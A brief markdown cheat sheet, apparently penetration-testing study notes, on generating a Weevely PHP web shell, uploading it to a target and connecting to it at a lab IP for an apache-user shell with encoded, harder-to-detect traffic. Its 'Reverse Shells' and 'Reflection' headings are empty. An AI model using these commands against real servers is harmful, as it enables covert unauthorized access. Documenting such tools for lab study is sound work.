## Weevely
* Weevely encodes tcp transmissions so that web shell traffic is harder to detect.
* To create a new Weevely script run the following command:
  * `weevely generate password filename.php`
  * You will need this password to use the weevely script on the target machine
* Upload the weevely script that was generated to the target machine
* Now execute the script from your machine with the following:
  * `weevely http://10.0.10.12/upload/filename.php password`
* You should now have a shell into the target machine as the apache user. Along with this, the traffic should be encoded and harder to detect.

## Reverse Shells


## Reflection